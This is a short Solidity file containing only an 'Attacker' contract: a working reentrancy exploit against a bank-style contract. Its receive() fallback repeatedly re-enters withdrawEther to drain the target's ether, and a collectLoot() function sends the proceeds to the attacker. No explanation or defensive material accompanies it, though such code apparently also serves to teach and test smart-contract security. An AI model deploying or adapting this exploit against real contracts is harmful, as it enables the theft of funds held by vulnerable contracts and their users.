// SPDX-License-Identifier: LGPL-3.0-only
pragma solidity 0.8.24;

interface IBank {
    function depositEther() external payable;
    function withdrawEther(uint256 amount_) external;
    function userBalance(address user_) external view returns (uint256);
}

contract Attacker {
    IBank public bank;
    address public owner;
    uint256 public attackAmount;

    constructor(address bankAddress_) {
        bank = IBank(bankAddress_);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value > 0, "Send ether to attack");
        attackAmount = msg.value;

        bank.depositEther{value: msg.value}();
        bank.withdrawEther(attackAmount);
    }

    receive() external payable {
    if (
        bank.userBalance(address(this)) >= attackAmount &&
        address(bank).balance >= attackAmount
    ) {
        bank.withdrawEther(attackAmount);
    }
    }

    function collectLoot() external {
        require(msg.sender == owner, "Not allowed");
        (bool success, ) = owner.call{value: address(this).balance}("");
        require(success, "Withdraw failed");
    }
}